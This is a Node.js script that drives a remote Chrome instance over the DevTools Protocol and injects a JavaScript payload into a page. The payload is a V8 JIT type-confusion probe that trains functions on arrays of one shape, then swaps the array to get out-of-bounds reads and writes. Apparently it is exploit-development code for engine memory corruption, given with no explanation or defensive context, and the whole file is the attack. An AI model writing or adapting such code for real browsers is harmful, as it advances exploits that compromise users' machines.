const host='192.168.9.96', port='9222';
const targets=await (await fetch(`http://${host}:${port}/json`)).json();
const page=targets.find(t=>t.type==='page')||targets[0];
const ws=new WebSocket(page.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={}){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});ws.send(JSON.stringify({id:mid,method:m,params:p}));setTimeout(()=>{if(pending.has(mid)){pending.delete(mid);rej(new Error('timeout'));}},30000);});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
const ft=await send('Page.getFrameTree');
const frameId=ft.frameTree.frame.id;
const expr=`
function foo(y) { x = y; }
function oobRead() { return [x[20],x[24]]; }
function oobWrite(addr) { x[24] = addr; }
var arr0 = new Array(10); arr0.fill(1); arr0.a = 1;
var arr1 = new Array(10); arr1.fill(2); arr1.a = 1;
var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
var x = arr0;
var arr = new Array(30); arr.fill(7); arr.a = 1;
var b = new Array(1); b.fill(1);
var writeArr = [1.1];
foo(arr1);
arr2[0] = 1.1;
function d1(){ for (let i=0;i<5000;i++) foo(arr1); }
function d2(){ for (let i=0;i<5000;i++) foo(arr1); }
function d3(){ for (let i=0;i<5000;i++) foo(arr1); }
function d4(){ for (let i=0;i<5000;i++) foo(arr1); }
d1(); d2(); d3(); d4();
x[0] = 1.1;
function r1(){ var s; for (let i=0;i<5000;i++) s=oobRead(); return s; }
function r2(){ var s; for (let i=0;i<5000;i++) s=oobRead(); return s; }
function r3(){ var s; for (let i=0;i<5000;i++) s=oobRead(); return s; }
function r4(){ var s; for (let i=0;i<5000;i++) s=oobRead(); return s; }
r1(); r2(); r3(); r4();
function w1(){ for (let i=0;i<5000;i++) oobWrite(1.1); }
function w2(){ for (let i=0;i<5000;i++) oobWrite(1.1); }
function w3(){ for (let i=0;i<5000;i++) oobWrite(1.1); }
function w4(){ for (let i=0;i<5000;i++) oobWrite(1.1); }
w1(); w2(); w3(); w4();
foo(arr);
var r = oobRead();
JSON.stringify({r0:String(r[0]), r1:String(r[1]), x0:String(x[0]), isArr:(x===arr)});
`;
const w=await send('Page.createIsolatedWorld',{frameId, worldName:'t9'+Date.now()});
const r=await send('Runtime.evaluate',{expression:expr,returnByValue:true,contextId:w.executionContextId});
console.log(r.result&&r.result.value);
ws.close();process.exit(0);
